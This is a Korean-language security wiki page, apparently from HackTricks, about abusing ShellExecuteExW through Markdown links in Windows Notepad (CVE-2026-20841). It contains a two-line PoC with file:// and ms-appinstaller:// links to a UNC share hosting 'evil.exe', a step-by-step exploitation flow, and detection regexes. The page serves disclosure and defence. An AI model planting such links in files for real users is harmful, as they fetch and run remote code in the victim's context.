# <span class="translation-source-anchor" id="windows-protocol-handler--shellexecute-abuse-markdown-renderers"></span>Windows 프로토콜 처리기 / ShellExecute 악용 (Markdown 렌더러)

{{#include ../banners/hacktricks-training.md}}

Markdown 또는 HTML을 렌더링하는 Windows 애플리케이션은 클릭한 대상을 `ShellExecuteExW`에 전달할 수 있습니다. ShellExecute는 등록된 URI 스킴과 파일 연결을 전달하므로, 렌더러는 모든 링크가 HTTP(S)라고 가정하는 대신 명시적인 허용 목록을 사용해야 합니다. 아래의 Notepad 동작 설명은 CVE-2026-20841에 관한 것이며, 모든 렌더러에 일반화해서는 안 됩니다.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="shellexecuteexw-surface-in-windows-notepad-markdown-mode"></span>Windows Notepad Markdown 모드의 ShellExecuteExW 공격 표면
- Notepad는 `sub_1400ED5D0()`의 고정 문자열 비교를 통해 **`.md` 확장자에만 Markdown 모드를 선택합니다** .<sup>[[1]](#references)</sup>
- 지원되는 Markdown 링크:
  - 표준: `[text](target)`
  - 자동 링크: `<target>` (`[target](target)`로 렌더링됨). 따라서 페이로드와 탐지에는 두 구문 모두 중요합니다.
- 링크 클릭은 `sub_140170F60()`에서 처리되며, 이 함수는 약한 필터링을 수행한 다음 `ShellExecuteExW`를 호출합니다.
- `ShellExecuteExW`는 HTTP(S)에만 국한되지 않고 **구성된 모든 프로토콜 처리기**에 전달합니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="payload-considerations"></span>페이로드 관련 고려 사항
- 링크의 모든 `\\` 시퀀스는 `ShellExecuteExW` 호출 전에 **`\`로 정규화**되므로 UNC/경로 구성 및 탐지에 영향을 줍니다.
- `.md` 파일은 **기본적으로 Notepad와 연결되어 있지 않습니다**. 따라서 피해자가 파일을 Notepad에서 직접 열고 링크를 클릭해야 하지만, 일단 렌더링되면 링크를 클릭할 수 있습니다.
- 위험한 예시 스킴:<sup>[[1]](#references)</sup>
  - 로컬/UNC 페이로드를 실행하는 `file://`.
  - App Installer 흐름을 트리거하는 `ms-appinstaller://`. 로컬에 등록된 다른 스킴도 악용될 수 있습니다.

### <span class="translation-source-anchor" id="minimal-poc-markdown"></span>최소 PoC Markdown
```markdown
[run](file://\\192.0.2.10\\share\\evil.exe)
<ms-appinstaller://\\192.0.2.10\\share\\pkg.appinstaller>
```

### <span class="translation-source-anchor" id="exploitation-flow"></span>악용 흐름
1. Notepad가 Markdown으로 렌더링하도록 **`.md` 파일**을 만듭니다.
2. 위험한 URI 스킴(`file:`, `ms-appinstaller:` 또는 설치된 모든 처리기)을 사용하는 링크를 삽입합니다.
3. 파일을 전달하고(HTTP/HTTPS/FTP/IMAP/NFS/POP3/SMTP/SMB 또는 유사 방식) 사용자가 Notepad에서 파일을 열도록 유도합니다.
4. 클릭하면 **정규화된 링크**가 `ShellExecuteExW`에 전달되고, 해당 프로토콜 처리기가 참조된 콘텐츠를 사용자 컨텍스트에서 실행합니다.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="detection-ideas"></span>탐지 아이디어
- 문서를 전송하는 데 흔히 사용되는 포트/프로토콜을 통한 `.md` 파일 전송을 모니터링합니다: `20/21 (FTP)`, `80 (HTTP)`, `443 (HTTPS)`, `110 (POP3)`, `143 (IMAP)`, `25/587 (SMTP)`, `139/445 (SMB/CIFS)`, `2049 (NFS)`, `111 (portmap)`.
- Markdown 링크(표준 형식 및 자동 링크)를 파싱하고 **대소문자를 구분하지 않고** `file:` 또는 `ms-appinstaller:`를 찾습니다.
- 원격 리소스 액세스를 포착하기 위한 공급업체 제공 정규식:
```
(\x3C|\[[^\x5d]+\]\()file:(\x2f|\x5c\x5c){4}
(\x3C|\[[^\x5d]+\]\()ms-appinstaller:(\x2f|\x5c\x5c){2}
```
- ZDI가 설명한 공급업체 수정 사항은 허용되는 대상을 로컬 파일과 HTTP(S)로 제한합니다. 등록된 공격 표면은 시스템마다 다르므로 필요에 따라 다른 설치된 프로토콜 처리기도 탐지 대상에 포함하세요.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료
- [1] [CVE-2026-20841: Windows 메모장의 임의 코드 실행](https://www.thezdi.com/blog/2026/2/19/cve-2026-20841-arbitrary-code-execution-in-the-windows-notepad)
- [2] [CVE-2026-20841 개념 증명](https://github.com/BTtea/CVE-2026-20841-PoC)
- [3] [Microsoft Learn — `ShellExecuteExW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexw)

{{#include ../banners/hacktricks-training.md}}
